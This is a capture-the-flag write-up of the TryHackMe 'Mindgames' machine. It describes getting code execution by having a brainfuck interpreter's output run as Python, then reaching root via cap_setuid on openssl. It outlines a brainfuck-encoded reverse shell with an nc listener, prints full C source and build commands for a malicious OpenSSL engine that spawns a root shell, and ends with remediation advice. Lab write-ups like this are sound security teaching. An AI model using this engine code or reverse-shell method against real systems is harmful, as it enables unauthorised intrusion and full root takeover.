# Mindgames

**Platform:** TryHackMe
**Category:** Web — server-side code execution → Linux capability privilege escalation

## Summary

The app runs a "brainfuck" interpreter server-side and then **executes the interpreter's
output as Python code**, giving a direct code-execution primitive. A brainfuck-encoded
reverse shell lands a foothold. Root comes from abusing the `cap_setuid` capability set
on `openssl`.

## Recon

```
nmap -sC -sV <ip>
80/tcp open  http
```

The homepage has a "Try before you buy" box that POSTs raw text to `/api/bf`
(`Content-Type: text/plain`, body = source code). The response is rendered into the page
via `.textContent` (confirmed in `main.js`), so output comes back verbatim.

Fingerprinting:

- `GET /api/bf` → `404 page not found` — the bare-bones body is the Go `net/http` default
  handler, so the server is written in Go.
- POSTing the page's own "Hello, World" brainfuck sample returns `Hello, World`, confirming
  a live **server-side** interpreter (not client-side `eval`).

## Foothold — the interpreter output is executed as Python

Fuzzing the raw input leaks nothing (junk characters are silently stripped, which is just
a correct brainfuck interpreter). The interesting question is what happens to the
interpreter's **output**.

Encoding the literal string `{{7}}` as brainfuck and submitting it returns:

```
Traceback (most recent call last):
  File "<string>", line 1, in <module>
TypeError: unhashable type: 'set'
```

A mis-encoded earlier attempt (`{{}7}`) had returned a Python `SyntaxError`. So the
backend takes the brainfuck program's **printed output** and runs it through Python
`eval`/`exec`. That is a direct code-execution primitive: whatever the brainfuck program
prints becomes Python that the server runs.

### Exploit

1. Take a standard Python 3 reverse-shell one-liner with the attacker IP/port.
2. Convert that string to brainfuck (any text-to-brainfuck converter works — the program
   just needs to *print* the one-liner).
3. Start a listener (`nc -lvnp <port>`), submit the brainfuck via the web form.

The server prints the one-liner, executes it as Python, and connects back → shell as the
service user → `user.txt`.

## Privilege escalation — `cap_setuid` on `openssl`

Enumerating file capabilities:

```bash
getcap -r / 2>/dev/null
/usr/bin/mtr-packet          = cap_net_raw+ep
/usr/bin/openssl             = cap_setuid+ep
/home/.../server             = cap_net_bind_service+ep   # how the Go app binds :80 unprivileged
```

`cap_setuid+ep` on `openssl` lets that process call `setuid(0)` regardless of the calling
user's real UID — the kernel checks the effective capability set, not whether the caller
is root. `openssl` can load a custom **engine** (a shared object), which gives arbitrary
native code execution inside a process that may `setuid(0)`.

Write an engine whose entry point escalates and spawns a shell:

```c
// rootshell.c  — loaded as an OpenSSL engine
#include <openssl/engine.h>
#include <unistd.h>
#include <stdlib.h>

static int bind(ENGINE *e, const char *id) {
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}
IMPLEMENT_DYNAMIC_BIND_FN(bind)
IMPLEMENT_DYNAMIC_CHECK_FN()
```

```bash
gcc -fPIC -c rootshell.c -o rootshell.o
gcc -shared -lcrypto -o rootshell.so rootshell.o
```

Transfer `rootshell.so` to the target and load it through `openssl`'s engine mechanism;
the `bind` function runs `setuid(0)` (permitted by the capability) and drops a root shell
→ `root.txt`.

## Remediation

- **Never execute interpreter/user output as code.** Don't feed the brainfuck output (or
  any user-derived string) into `eval`/`exec`. If dynamic evaluation is unavoidable, run
  it in a hardened, isolated sandbox with no `eval` of attacker-influenced data.
- **Don't grant `cap_setuid` to general-purpose tools.** `openssl` with `cap_setuid`
  effectively hands out root. Remove unnecessary file capabilities (`setcap -r`), and
  grant only the narrow capability a service truly needs (e.g. `cap_net_bind_service` for
  binding low ports).
- Apply least privilege and review `getcap -r /` as part of hardening.
